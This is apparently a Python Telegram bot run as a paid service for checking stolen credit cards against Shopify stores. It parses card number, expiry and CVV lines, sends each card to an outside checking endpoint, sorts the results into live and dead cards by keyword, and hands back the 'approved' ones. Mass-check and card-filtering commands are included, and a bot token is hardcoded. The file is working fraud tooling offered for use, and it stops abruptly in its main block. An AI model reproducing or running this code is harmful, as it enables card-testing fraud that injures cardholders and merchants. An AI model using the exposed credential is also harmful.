import os
import re
import time
import aiohttp
import asyncio
import json
import random
from datetime import datetime, timedelta
from telegram import Update
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes

# Bot Token
TOKEN = '8318533881:AAH51F98xhAKxyZzRgpt02wkh2PQjTk-nxQ'

# Storage for user Shopify sites
user_sites = {}

# Admin and subscription management
ADMINS = [5512112159]  # Replace with your admin user ID
OWNER_ID = 5512112159  # Replace with your owner user ID
subscriptions = {}
user_states = {}

# Regex for card formats
cc_pattern = re.compile(r'\b(\d{12,16})[|](\d{2})[|](\d{2,4})[|](\d{3,4})\b')

# Approved and declined keywords
APPROVED = ["Thank You", "INSUFFICIENT_FUNDS", "INCORRECT_CVC", "INCORRECT_CVV", "3D_AUTHENTICATION", 
            "/post_purchase", "/thank_you", "Your order is confirmed", "ThankYou", "thankyou", 
            "thank_you", "SUCCESS", "success", "classicThankYouPageUrl", "Order confirmed"]
DECLINED = ["Receipt ID is empty", "Handle is empty", "3ds cc", "CARD_DECLINED", "AUTHORIZATION_ERROR", 
            "Cloudflare Bypass Failed", "Product id is empty", "GENERIC_ERROR", "DECLINED", "Declined",
            "Invalid", "INVALID", "Failed", "FAILED", "Error", "ERROR"]

# Global variable to control mass checking
mass_check_active = False
current_mass_check_task = None
approved_results_mass = []
live_count_mass = 0
dead_count_mass = 0
error_count_mass = 0
total_cards_mass = 0
current_index_mass = 0
dashboard_message_id = None

# Load data from files
def load_data():
    global subscriptions, user_sites, ADMINS
    try:
        if os.path.exists('subscriptions.json'):
            with open('subscriptions.json', 'r') as f:
                subscriptions = json.load(f)
        if os.path.exists('user_sites.json'):
            with open('user_sites.json', 'r') as f:
                user_sites = json.load(f)
        if os.path.exists('admins.json'):
            with open('admins.json', 'r') as f:
                ADMINS = json.load(f)
    except:
        pass

# Save data to files
def save_data():
    with open('subscriptions.json', 'w') as f:
        json.dump(subscriptions, f)
    with open('user_sites.json', 'w') as f:
        json.dump(user_sites, f)
    with open('admins.json', 'w') as f:
        json.dump(ADMINS, f)

# Check if user is admin
def is_admin(user_id):
    return user_id in ADMINS

# Check if user is owner
def is_owner(user_id):
    return user_id == OWNER_ID

# Check if user is subscribed
def is_subscribed(user_id):
    if user_id in ADMINS:
        return True
    if user_id not in subscriptions:
        return False
    expiry_date = datetime.fromisoformat(subscriptions[user_id]['expiry'])
    return datetime.now() < expiry_date

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text(
            "❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!\n"
            "ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ ᴛᴏ ɢᴇᴛ ᴀᴄᴄᴇss ᴛᴏ ᴛʜᴇ ʙᴏᴛ."
        )
        return
        
    await update.message.reply_text(
        "✧ ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴀᴜᴛᴏ sʜᴏᴘɪғʏ ᴄʜᴇᴄᴋᴇʀ ✧\n"
        "⟣ /sh - ғᴏʀ ᴄʜᴇᴄᴋ sɪɴɢʟᴇ\n"
        "⟣ /msh - ғᴏʀ ᴍᴀss ᴄʜᴇᴄᴋ\n"
        "⟣ /add - ғᴏʀ ᴀᴅᴅ ʏᴏᴜʀ sɪᴛᴇ\n"
        "⟣ /vs - ᴠɪᴇᴡ ʏᴏᴜʀ sɪᴛᴇ\n"
        "⟣ /fl - ғɪʟᴛᴇʀ ᴄᴄs\n"
        "⟣ /stop - sᴛᴏᴘ ᴍᴀss ᴄʜᴇᴄᴋɪɴɢ\n"
        "⟣ /info - ᴠɪᴇᴡ ʏᴏᴜʀ sᴜʙsᴄʀɪᴘᴛɪᴏɴ ɪɴғᴏ"
    )

# Admin commands
async def admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ ᴀᴅᴍɪɴ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    await update.message.reply_text(
        "👑 ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ:\n"
        "⟣ /adduser <user_id> <days> - ᴀᴅᴅ ᴜsᴇʀ sᴜʙsᴄʀɪᴘᴛɪᴏɴ\n"
        "⟣ /deluser <user_id> - ʀᴇᴍᴏᴠᴇ ᴜsᴇʀ sᴜʙsᴄʀɪᴘᴛɪᴏɴ\n"
        "⟣ /users - ʟɪsᴛ ᴀʟʟ ᴜsᴇʀs\n"
        "⟣ /stats - ʙᴏᴛ sᴛᴀᴛɪsᴛɪᴄs\n"
        "⟣ /promote <user_id> - ᴘʀᴏᴍᴏᴛᴇ ᴜsᴇʀ ᴛᴏ ᴀᴅᴍɪɴ (ᴏᴡɴᴇʀ ᴏɴʟʏ)\n"
        "⟣ /demote <user_id> - ᴅᴇᴍᴏᴛᴇ ᴀᴅᴍɪɴ (ᴏᴡɴᴇʀ ᴏɴʟʏ)\n"
        "⟣ /broadcast - ʙʀᴏᴀᴅᴄᴀsᴛ ᴍᴇssᴀɢᴇ ᴛᴏ ᴀʟʟ ᴜsᴇʀs"
    )

async def promote_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_owner(user_id):
        await update.message.reply_text("❌ ᴏᴡɴᴇʀ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    if len(context.args) < 1:
        await update.message.reply_text("ᴜsᴀɢᴇ: /promote <user_id>")
        return
        
    try:
        target_user = int(context.args[0])
        if target_user in ADMINS:
            await update.message.reply_text("ᴜsᴇʀ ɪs ᴀʟʀᴇᴀᴅʏ ᴀɴ ᴀᴅᴍɪɴ!")
            return
            
        ADMINS.append(target_user)
        save_data()
        await update.message.reply_text(f"✅ ᴜsᴇʀ {target_user} ᴘʀᴏᴍᴏᴛᴇᴅ ᴛᴏ ᴀᴅᴍɪɴ!")
    except ValueError:
        await update.message.reply_text("ɪɴᴠᴀʟɪᴅ ᴜsᴇʀ ɪᴅ")

async def demote_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_owner(user_id):
        await update.message.reply_text("❌ ᴏᴡɴᴇʀ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    if len(context.args) < 1:
        await update.message.reply_text("ᴜsᴀɢᴇ: /demote <user_id>")
        return
        
    try:
        target_user = int(context.args[0])
        if target_user == OWNER_ID:
            await update.message.reply_text("❌ ᴄᴀɴɴᴏᴛ ᴅᴇᴍᴏᴛᴇ ᴏᴡɴᴇʀ!")
            return
            
        if target_user in ADMINS:
            ADMINS.remove(target_user)
            save_data()
            await update.message.reply_text(f"✅ ᴜsᴇʀ {target_user} ᴅᴇᴍᴏᴛᴇᴅ ғʀᴏᴍ ᴀᴅᴍɪɴ!")
        else:
            await update.message.reply_text("ᴜsᴇʀ ɪs ɴᴏᴛ ᴀɴ ᴀᴅᴍɪɴ")
    except ValueError:
        await update.message.reply_text("ɪɴᴠᴀʟɪᴅ ᴜsᴇʀ ɪᴅ")

async def add_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ ᴀᴅᴍɪɴ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    if len(context.args) < 2:
        await update.message.reply_text("ᴜsᴀɢᴇ: /adduser <user_id> <days>")
        return
        
    try:
        target_user = int(context.args[0])
        days = int(context.args[1])
        expiry = datetime.now() + timedelta(days=days)
        subscriptions[target_user] = {
            'expiry': expiry.isoformat(),
            'added_by': user_id,
            'added_on': datetime.now().isoformat()
        }
        save_data()
        await update.message.reply_text(f"✅ ᴜsᴇʀ {target_user} ᴀᴅᴅᴇᴅ ғᴏʀ {days} ᴅᴀʏs!")
    except ValueError:
        await update.message.reply_text("ɪɴᴠᴀʟɪᴅ ᴜsᴇʀ ɪᴅ ᴏʀ ᴅᴀʏs")

async def del_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ ᴀᴅᴍɪɴ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    if len(context.args) < 1:
        await update.message.reply_text("ᴜsᴀɢᴇ: /deluser <user_id>")
        return
        
    try:
        target_user = int(context.args[0])
        if target_user in subscriptions:
            del subscriptions[target_user]
            save_data()
            await update.message.reply_text(f"✅ ᴜsᴇʀ {target_user} ʀᴇᴍᴏᴠᴇᴅ!")
        else:
            await update.message.reply_text("ᴜsᴇʀ ɴᴏᴛ ғᴏᴜɴᴅ")
    except ValueError:
        await update.message.reply_text("ɪɴᴠᴀʟɪᴅ ᴜsᴇʀ ɪᴅ")

async def list_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ ᴀᴅᴍɪɴ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    if not subscriptions:
        await update.message.reply_text("ɴᴏ ᴜsᴇʀs ғᴏᴜɴᴅ")
        return
        
    user_list = []
    for uid, data in subscriptions.items():
        expiry = datetime.fromisoformat(data['expiry'])
        days_left = (expiry - datetime.now()).days
        user_list.append(f"ᴜsᴇʀ {uid}: {days_left} ᴅᴀʏs ʟᴇғᴛ")
        
    await update.message.reply_text("\n".join(user_list))

async def user_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    
    if user_id in subscriptions:
        expiry = datetime.fromisoformat(subscriptions[user_id]['expiry'])
        days_left = (expiry - datetime.now()).days
        added_by = subscriptions[user_id]['added_by']
        added_on = datetime.fromisoformat(subscriptions[user_id]['added_on']).strftime("%Y-%m-%d")
        
        await update.message.reply_text(
            f"👤 ᴜsᴇʀ ɪɴғᴏʀᴍᴀᴛɪᴏɴ:\n\n"
            f"⟣ ᴜsᴇʀɴᴀᴍᴇ: @{username}\n"
            f"⟣ ᴜsᴇʀ ɪᴅ: {user_id}\n"
            f"⟣ sᴜʙsᴄʀɪᴘᴛɪᴏɴ ᴇxᴘɪʀʏ: {expiry.strftime('%Y-%m-%d')}\n"
            f"⟣ ᴅᴀʏs ʟᴇғᴛ: {days_left}\n"
            f"⟣ ᴀᴅᴅᴇᴅ ʙʏ: {added_by}\n"
            f"⟣ ᴀᴅᴅᴇᴅ ᴏɴ: {added_on}\n"
            f"⟣ sᴛᴀᴛᴜs: {'ᴀᴄᴛɪᴠᴇ ✅' if days_left > 0 else 'ᴇxᴘɪʀᴇᴅ ❌'}"
        )
    else:
        await update.message.reply_text(
            "❌ ɴᴏ sᴜʙsᴄʀɪᴘᴛɪᴏɴ ғᴏᴜɴᴅ!\n"
            "ᴄᴏɴᴛᴀᴄᴛ ᴀᴅᴍɪɴ ᴛᴏ ɢᴇᴛ ᴀᴄᴄᴇss."
        )

async def bot_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ ᴀᴅᴍɪɴ ᴏɴʟʏ ᴄᴏᴍᴍᴀɴᴅ!")
        return
        
    total_users = len(subscriptions)
    active_users = sum(1 for uid in subscriptions if is_subscribed(uid))
    expired_users = total_users - active_users
    total_admins = len(ADMINS)
    
    await update.message.reply_text(
        f"📊 ʙᴏᴛ sᴛᴀᴛɪsᴛɪᴄs:\n\n"
        f"⟣ ᴛᴏᴛᴀʟ ᴜsᴇʀs: {total_users}\n"
        f"⟣ ᴀᴄᴛɪᴠᴇ ᴜsᴇʀs: {active_users}\n"
        f"⟣ ᴇxᴘɪʀᴇᴅ ᴜsᴇʀs: {expired_users}\n"
        f"⟣ ᴀᴅᴍɪɴs: {total_admins}\n"
        f"⟣ sʜᴏᴘɪғʏ sɪᴛᴇs sᴛᴏʀᴇᴅ: {sum(len(sites) for sites in user_sites.values())}"
    )

async def stop_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global mass_check_active, current_mass_check_task, dashboard_message_id
    
    if not mass_check_active:
        await update.message.reply_text("⟣ ɴᴏ ᴀᴄᴛɪᴠᴇ ᴍᴀss ᴄʜᴇᴄᴋ ᴛᴏ sᴛᴏᴘ.")
        return
    
    mass_check_active = False
    if current_mass_check_task:
        current_mass_check_task.cancel()
    
    # Delete dashboard message if exists
    if dashboard_message_id:
        try:
            await context.bot.delete_message(
                chat_id=update.effective_chat.id,
                message_id=dashboard_message_id
            )
        except:
            pass
        dashboard_message_id = None
    
    await update.message.reply_text("⟣ sᴛᴏᴘᴘɪɴɢ ᴍᴀss ᴄʜᴇᴄᴋ...")
    
    # Send the results obtained so far
    username = update.effective_user.username or "Unknown"
    
    with open("check_partial.txt", "w") as f:
        if approved_results_mass:
            f.write("✧ APPROVED CARDS ✧\n")
            f.write("━━━━━━━━━━━━━━━━━━━━━━━\n")
            f.write("\n".join(approved_results_mass))
        else:
            f.write("No approved cards found.")

    await update.message.reply_document(
        document=open("check_partial.txt", "rb"),
        filename="check_partial.txt",
        caption=f"✧ ᴘᴀʀᴛɪᴀʟ ᴄᴀʀᴅ ᴄʜᴇᴄᴋ ʀᴇsᴜʟᴛs ✧\n\n"
                f"⟣ ᴛᴏᴛᴀʟ ᴄᴀʀᴅs : {total_cards_mass}\n"
                f"⟣ ᴄʜᴇᴄᴋᴇᴅ sᴏ ғᴀʀ : {current_index_mass}\n"
                f"✅ ᴀᴘᴘʀᴏᴠᴇᴅ : {len(approved_results_mass)}\n"
                f"❌ ᴅᴇᴄʟɪɴᴇᴅ : {dead_count_mass}\n"
                f"⚠️ ᴇʀʀᴏʀ : {error_count_mass}\n\n"
                f"⌁ ᴄʜᴇᴋᴇᴅ ʙʏ : @{username}\n━━━━━━━━━━━━━━━━"
    )

async def add_site(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    if len(context.args) == 0:
        await update.message.reply_text("✧ ᴜsᴀɢᴇ: /add yourshopifysite.com")
        return
    
    if user_id not in user_sites:
        user_sites[user_id] = []
    
    sites_added = []
    for site in context.args:
        if site.strip():
            user_sites[user_id].append(site.strip())
            sites_added.append(site.strip())
    
    if sites_added:
        sites_list = "\n".join(sites_added)
        await update.message.reply_text(
            f"✧ sɪᴛᴇs ᴀᴅᴅᴇᴅ ✧\n"
            f"⟣ sᴛᴀᴛᴜs : sᴜᴄᴄᴇss\n"
            f"⟣ sɪᴛᴇs : \n{sites_list}\n"
            f"⌁ ɴᴏᴡ ʏᴏᴜ ᴄᴀɴ ᴜsᴇ /sh ᴄᴏᴍᴍᴀɴᴅ\n"
            f"⌁ ᴍᴀss ᴄʜᴇᴋ ᴄᴏᴍᴍᴀɴᴅ : /msh\n━━━━━━━━━━━━━━━━"
        )
        save_data()
    else:
        await update.message.reply_text("✧ ɴᴏ ᴠᴀʟɪᴅ sɪᴛᴇs ᴘʀᴏᴠɪᴅᴇᴅ ✧")

async def view_site(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    sites = user_sites.get(user_id, [])
    if sites:
        sites_list = "\n".join(sites)
        await update.message.reply_text(f"✧ ʏᴏᴜʀ sʜᴏᴘɪғʏ sɪᴛᴇs ✧\n{sites_list}")
    else:
        await update.message.reply_text(
            "✧ ᴄᴀʀᴅ ᴄʜᴇᴋ ✧\n\n"
            "⟣ sᴛᴀᴛᴜs : ɴᴏ sɪᴛᴇs ғᴏᴜɴᴅ\n"
            "⟣ ʀᴇᴀsᴏɴ : ʏᴏᴜ ʜᴀᴠᴇɴ'ᴛ ᴀᴅᴅᴇᴅ ᴀɴʏ sɪᴛᴇs\n"
            "⌁ ᴀᴄᴛɪᴏɴ : ᴜsᴇ /add site1 site2 site3\n━━━━━━━━━━━━━━━━"
        )

async def file_received(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    document = update.message.document
    if not document.file_name.endswith(".txt"):
        await update.message.reply_text("⟣ ᴏɴʟʏ .ᴛxᴛ ғɪʟᴇs ᴀʀᴇ sᴜᴘᴘᴏʀᴛᴇᴅ.")
        return
    await update.message.reply_text(f"⟣ ғɪʟᴇ ʀᴇᴄᴇɪᴠᴇᴅ : {document.file_name}")

async def check_card(cc, sites):
    site = random.choice(sites)
    url = f"https://php-bdad6.wasmer.app/?cc={cc}&site={site}"
    
    # Custom timeout settings
    timeout = aiohttp.ClientTimeout(total=30, connect=10, sock_connect=10, sock_read=20)
    
    async with aiohttp.ClientSession(timeout=timeout) as session:
        try:
            async with session.get(url) as resp:
                data = await resp.text()
                return json.loads(data)
        except asyncio.TimeoutError:
            return {"Response": "Timeout Error", "cc": cc}
        except aiohttp.ClientError:
            return {"Response": "Connection Error", "cc": cc}
        except json.JSONDecodeError:
            return {"Response": "Invalid Response", "cc": cc}
        except Exception:
            return {"Response": "Unknown Error", "cc": cc}

async def show_dashboard(total, live, dead, pending, current_index, current_card, current_response, update, context):
    global dashboard_message_id
    
    progress = int((current_index / total) * 20)  # 20-block progress bar
    bar = "█" * progress + "░" * (20 - progress)
    percent = int((current_index / total) * 100)
    
    # Truncate long responses for display
    if current_response and len(current_response) > 50:
        display_response = current_response[:50] + "..."
    else:
        display_response = current_response or "Waiting for response..."

    dashboard_text = (
        f"✧ ᴍᴀss ᴄᴀʀᴅ ᴄʜᴇᴄᴋ ✧\n\n"
        f"⟣ sᴛᴀᴛᴜs : ᴘʀᴏᴄᴇssɪɴɢ ⏳\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🔹 ᴛᴏᴛᴀʟ ᴄᴀʀᴅs : {total}\n\n"
        f"✅ ʟɪᴠᴇ   : {live}\n"
        f"❌ ᴅᴇᴀᴅ   : {dead}\n"
        f"⚡ ᴘᴇɴᴅɪɴɢ: {pending}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⟣ ᴄᴜʀʀᴇɴᴛʟʏ ᴄʜᴇᴄᴋɪɴɢ...\n\n"
        f"💳 #{current_index} → `{current_card}`\n"
        f"📨 ʀᴇsᴘᴏɴsᴇ : `{display_response}`\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Progress : [{bar}] {percent}%\n\n"
        f"⟣ ᴜsᴇ /stop ᴛᴏ ᴄᴀɴᴄᴇʟ ᴄʜᴇᴋᴋɪɴɢ"
    )
    
    try:
        if dashboard_message_id:
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=dashboard_message_id,
                text=dashboard_text,
                parse_mode="Markdown"
            )
        else:
            msg = await update.message.reply_text(dashboard_text, parse_mode="Markdown")
            dashboard_message_id = msg.message_id
    except Exception as e:
        print(f"Error updating dashboard: {e}")
        # If message can't be edited, send a new one
        msg = await update.message.reply_text(dashboard_text, parse_mode="Markdown")
        dashboard_message_id = msg.message_id

async def mass_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global mass_check_active, current_mass_check_task, approved_results_mass
    global live_count_mass, dead_count_mass, error_count_mass, total_cards_mass, current_index_mass, dashboard_message_id
    
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await update.message.reply_text("⟣ ʀᴇᴘʟʏ ᴛᴏ ᴀ .ᴛxᴛ ғɪʟᴇ ᴡɪᴛʜ /msh ᴄᴏᴍᴍᴀɴᴅ.")
        return

    username = update.effective_user.username or "Unknown"
    sites = user_sites.get(user_id, [])
    if not sites:
        await update.message.reply_text("⟣ ᴘʟᴇᴀsᴇ sᴇᴛ ʏᴏᴜʀ sʜᴏᴘɪғʏ sɪᴛᴇs ᴜsɪɴɢ /add")
        return

    doc = update.message.reply_to_message.document
    file = await doc.get_file()
    path = await file.download_to_drive()

    with open(path, 'r') as f:
        lines = f.read().splitlines()

    cards = [line.strip() for line in lines if cc_pattern.match(line.strip())]
    total = len(cards)
    if total == 0:
        await update.message.reply_text("⟣ ɴᴏ ᴠᴀʟɪᴅ CC ꜰᴏᴜɴᴅ ɪɴ ᴛʜᴇ ғɪʟᴇ.")
        return

    # Reset global variables
    approved_results_mass = []
    live_count_mass = 0
    dead_count_mass = 0
    error_count_mass = 0
    total_cards_mass = total
    current_index_mass = 0
    mass_check_active = True
    dashboard_message_id = None

    start_time = time.time()
    
    # Send initial dashboard
    await show_dashboard(total, 0, 0, total, 0, "Starting...", "Waiting for response...", update, context)
    
    success_count = 0
    
    # Process cards one by one
    for index, cc in enumerate(cards):
        # Check if mass check was stopped
        if not mass_check_active:
            break
            
        try:
            # Update dashboard before processing
            current_index_mass = index
            pending = total - (live_count_mass + dead_count_mass + error_count_mass)
            await show_dashboard(
                total, live_count_mass, dead_count_mass, pending, index, cc, "Processing...", update, context
            )
            
            # Process the card
            res = await check_card(cc, sites)
            resp = res.get("Response", "No Response")
            gateway = res.get("Gateway", "N/A")
            price = res.get("Price", "N/A")
            
            # Convert response to string for case-insensitive matching
            resp_str = str(resp).upper()
            
            # Check for approved responses (case-insensitive)
            is_approved = any(key.upper() in resp_str for key in APPROVED)
            
            # Check for declined responses (case-insensitive)
            is_declined = any(key.upper() in resp_str for key in DECLINED)
            
            if is_approved:
                approved_results_mass.append(f"{cc} | {resp} | {gateway} | {price}")
                live_count_mass += 1
                success_count += 1
            elif is_declined:
                dead_count_mass += 1
            else:
                error_count_mass += 1
            
            # Update dashboard with current response
            pending = total - (live_count_mass + dead_count_mass + error_count_mass)
            await show_dashboard(
                total, live_count_mass, dead_count_mass, pending, index+1, cc, resp, update, context
            )
            
            # Small delay between cards to prevent overwhelming the system
            await asyncio.sleep(1)
                
        except asyncio.CancelledError:
            break
        except Exception as e:
            error_count_mass += 1
            # Update dashboard with error
            pending = total - (live_count_mass + dead_count_mass + error_count_mass)
            await show_dashboard(
                total, live_count_mass, dead_count_mass, pending, index+1, cc, f"Error: {str(e)}", update, context
            )
            continue

    # Count actual results
    approved = len(approved_results_mass)
    declined = dead_count_mass
    error = error_count_mass
    
    # Final results
    with open("check.txt", "w") as f:
        # Add header for approved cards
        if approved_results_mass:
            f.write("✧ APPROVED CARDS ✧\n")
            f.write("━━━━━━━━━━━━━━━━━━━━━━━\n")
            f.write("\n".join(approved_results_mass))
        else:
            f.write("No approved cards found.")

    end_time = time.time()
    taken = round(end_time - start_time, 2)

    # Delete dashboard message
    if dashboard_message_id:
        try:
            await context.bot.delete_message(
                chat_id=update.effective_chat.id,
                message_id=dashboard_message_id
            )
        except:
            pass
        dashboard_message_id = None

    # Reset mass check status
    mass_check_active = False

    await update.message.reply_document(
        document=open("check.txt", "rb"),
        filename="check.txt",
        caption=f"✧ ᴍᴀss ᴄᴀʀᴅ ᴄʜᴇᴄᴋ ʀᴇsᴜʟᴛs ✧\n\n"
                f"⟣ ᴛᴏᴛᴀʟ ᴄᴀʀᴅs : {total}\n"
                f"✅ ᴀᴘᴘʀᴏᴠᴇᴅ : {approved}\n"
                f"❌ ᴅᴇᴄʟɪɴᴇᴅ : {declined}\n"
                f"⚠️ ᴇʀʀᴏʀ : {error}\n"
                f"⟣ ᴛɪᴍᴇ : {taken} seconds\n\n"
                f"⌁ ᴄʜᴇᴄᴋᴇᴅ ʙʏ : @{username}\n"
                f"⌁ sɪᴛᴇs ᴜsᴇᴅ : {len(sites)}\n━━━━━━━━━━━━━━━━"
    )

async def single_check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    if not context.args:
        await update.message.reply_text("⟣ sᴇɴᴅ ᴀ ᴄᴀʀᴅ ɪɴ ғᴏʀᴍᴀᴛ cc|mm|yy|cvv ᴏʀ cc|mm|byyy|cvv")
        return

    username = update.effective_user.username or "Unknown"
    sites = user_sites.get(user_id, [])
    if not sites:
        await update.message.reply_text("⟣ ᴘʟᴇᴀsᴇ sᴇᴛ ʏᴏᴜʀ sʜᴏᴘɪғʏ sɪᴛᴇs ᴜsɪɴɢ /add")
        return

    cc = context.args[0]
    if not cc_pattern.match(cc):
        await update.message.reply_text("⟣ ɪɴᴠᴀʟɪᴅ ᴄᴀʀᴅ ꜰᴏʀᴍᴀᴛ.")
        return

    processing_msg = await update.message.reply_text(
        "✧ ᴘʟᴇᴀsᴇ ᴡᴀɪᴛ ✧\n\n"
        "⟣ sᴛᴀᴛᴜs : ᴄʜᴇᴄᴋɪɴɢ ᴄᴀʀᴅ\n━━━━━━━━━━━━━━━━"
    )

    start_time = time.time()
    res = await check_card(cc, sites)
    end_time = time.time()
    taken = round(end_time - start_time, 2)

    resp = res.get("Response", "No Response")
    gateway = res.get("Gateway", "N/A")
    price = res.get("Price", "N/A")
    
    # Convert response to string for case-insensitive matching
    resp_str = str(resp).upper()
    
    # Check for approved responses (case-insensitive)
    is_approved = any(key.upper() in resp_str for key in APPROVED)
    
    # Check for declined responses (case-insensitive)
    is_declined = any(key.upper() in resp_str for key in DECLINED)

    await processing_msg.delete()

    if is_approved:
        status = "ᴀᴘᴘʀᴏᴠᴇᴅ ✅"
    elif is_declined:
        status = "ᴅᴇᴄʟɪɴᴇᴅ ❌"
    else:
        status = "ᴇʀʀᴏʀ ⚠️"

    await update.message.reply_text(
        f"✧ ᴄᴀʀᴅ ᴄʜᴇᴋ ✧\n\n"
        f"⟣ ᴄᴀʀᴅ : {cc}\n"
        f"⟣ sᴛᴀᴛᴜs : {status}\n"
        f"⟣ ʀᴇsᴘᴏɴsᴇ : {resp}\n"
        f"⟣ ɢᴀᴛᴇᴡᴀʏ : {gateway}\n"
        f"⟣ ᴘʀɪᴄᴇ : {price}\n"
        f"⟣ ᴛɪᴍᴇ : {taken} seconds\n"
        f"⟣ sɪᴛᴇs ᴀᴠᴀɪʟᴀʙʟᴇ : {len(sites)}\n\n"
        f"⌁ ᴄʜᴇᴄᴋᴇᴅ ʙʏ : @{username}\n━━━━━━━━━━━━━━━━"
    )

async def filer(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_subscribed(user_id):
        await update.message.reply_text("❌ ʏᴏᴜ ᴅᴏɴ'ᴛ ʜᴀᴠᴇ ᴀɴ ᴀᴄᴛɪᴠᴇ sᴜʙsᴄʀɪᴘᴛɪᴏɴ!")
        return
        
    username = update.effective_user.username or "Unknown"

    cc_lines = []

    if update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document
        file = await doc.get_file()
        path = await file.download_to_drive()

        with open(path, 'r', errors="ignore") as f:
            lines = f.read().splitlines()
            cc_lines.extend(lines)

    elif update.message.reply_to_message and update.message.reply_to_message.text:
        text = update.message.reply_to_message.text
        cc_lines.extend(text.splitlines())

    else:
        await update.message.reply_text("⟣ ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴛᴇxᴛ / ғɪʟᴇ ᴡɪᴛʜ /fl")
        return

    filtered = []
    for line in cc_lines:
        matches = cc_pattern.findall(line)
        for m in matches:
            ccnum, mm, yy, cvv = m
            if len(yy) == 4:
                yy = yy[-2:]
            filtered.append(f"{ccnum}|{mm}|{yy}|{cvv}")

    total_found = len(filtered)
    filtered = list(dict.fromkeys(filtered))
    total_unique = len(filtered)
    removed = total_found - total_unique

    if total_unique == 0:
        await update.message.reply_text("⟣ ɴᴏ ᴠᴀʟɪᴅ ᴄᴄ ғᴏᴜɴᴅ.")
        return

    dashboard = (
        f"✧ ғɪʟᴛᴇʀ ʀᴇsᴜʟᴛ ✧\n\n"
        f"⟣ ᴛᴏᴛᴀʟ ғᴏᴜɴᴅ : {total_found}\n"
        f"⟣ ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇᴅ : {removed}\n"
        f"⟣ ғɪɴᴀʟ ᴄᴄ : {total_unique}\n"
        f"⌁ ғɪʟᴛᴇʀᴇᴅ ʙʏ : @{username}\n━━━━━━━━━━━━━━━━"
    )

    if total_unique < 10:
        cc_text = "```\n" + "\n".join(filtered) + "\n```"
        await update.message.reply_text(cc_text, parse_mode="Markdown")
        await update.message.reply_text(dashboard)
    else:
        with open("filtered.txt", "w") as f:
            f.write("\n".join(filtered))
        await update.message.reply_document(
            document=open("filtered.txt", "rb"),
            filename="filtered.txt",
            caption=dashboard
        )

if __name__ == '__main__':
    # Load data from files
    load_data()
    
    # Add error handlers for network issues
